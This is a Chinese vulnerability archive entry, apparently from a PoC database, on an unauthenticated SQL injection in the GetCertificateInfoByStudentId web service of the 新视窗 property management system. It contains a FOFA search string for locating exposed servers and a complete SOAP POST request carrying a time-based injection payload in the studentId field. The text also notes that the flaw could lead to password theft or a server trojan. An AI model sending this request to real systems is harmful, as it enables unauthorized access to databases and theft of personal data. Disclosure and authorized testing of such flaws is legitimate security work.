---
title: 新视窗新一代物业管理系统GetCertificateInfoByStudentId存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 新视窗新一代物业管理系统
published: '2024-06-11'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7256.html
biupoc_url: https://poc.biu.life/ti/19Y9-o6ReMB6RVTSdUvbUuL29SBIyQQSPzPb6vdz5A0dcn-z8sZNkc2Dlk_apgPXRFO5EOpEP7Dnuzs-CAlfTjuhkBwuKQnUgyDeTifIMcMjJI089dyL9vHXXhGGGShDB0dH6BRNXQL_IWLSy2Mf2Dc
references:
- https://www.ddpoc.com/DVB-2024-7256.html
---

# 新视窗新一代物业管理系统GetCertificateInfoByStudentId存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/19Y9-o6ReMB6RVTSdUvbUuL29SBIyQQSPzPb6vdz5A0dcn-z8sZNkc2Dlk_apgPXRFO5EOpEP7Dnuzs-CAlfTjuhkBwuKQnUgyDeTifIMcMjJI089dyL9vHXXhGGGShDB0dH6BRNXQL_IWLSy2Mf2Dc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：新视窗新一代物业管理系统
- **收录日期**：2024-06-11
- **PoC 状态**：Public

## 描述

新视窗物业管理系统属于专家型的物业管理软件，能够给物业公司内部管理提供全面的解决方案，具有房产管理、客户管理、租赁管理、仪表管理、财务收费、发票管理、合同管理、仓储管理、设施设备管理、客户服务管理、会员管理、人事管理、资产管理、日常办公、档案管理、企业网站、PDA客户服务等功能模块，能满足物业管理公司人事、财务、客服、工程、行政、质量等不同部门人员的工作要求。新视窗新一代物业管理系统GetCertificateInfoByStudentId存在SQL注入漏洞，攻击者可通过该漏洞获取数据库敏感信息。

## PoC

```http
## 新视窗新一代物业管理系统GetCertificateInfoByStudentId存在SQL注入漏洞



新视窗新一代物业管理系统的XML Web services接囗GetCertifcatelnfoBvStudentld 实例处存在SQL注入漏洞，未经身份验证的远程攻击者除了可以利用 SQL 注入漏洞获取数据库中的信息(例如，管理员后台密码、站点的用户个人信息)之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。



## fofa



```

body="BPMSite/ClientSupport/OCXInstall.aspx"

```



## poc



```

POST /OfficeManagement/RegisterManager/Report/Training/Report/GetprintData.asmx HTTP/1.1

Host: your-ip

Content-Type: text/xml; charset=utf-8

Content-Length: length

SOAPAction: "http://tempuri.org/GetCertificateInfoByStudentId"

 

<?xml version="1.0" encoding="utf-8"?>

<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">

  <soap:Body>

    <GetCertificateInfoByStudentId xmlns="http://tempuri.org/">

      <studentId>1;WAITFOR DELAY '0:0:5'--</studentId>

    </GetCertificateInfoByStudentId>

  </soap:Body>

</soap:Envelope>

```



![img](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202406211840774.png)
```

独立文件：[`pocs/2024/2024_新视窗新一代物业管理系统getcertificateinfobystudentid存在sql注入漏洞.http`](../../pocs/2024/2024_新视窗新一代物业管理系统getcertificateinfobystudentid存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7256.html
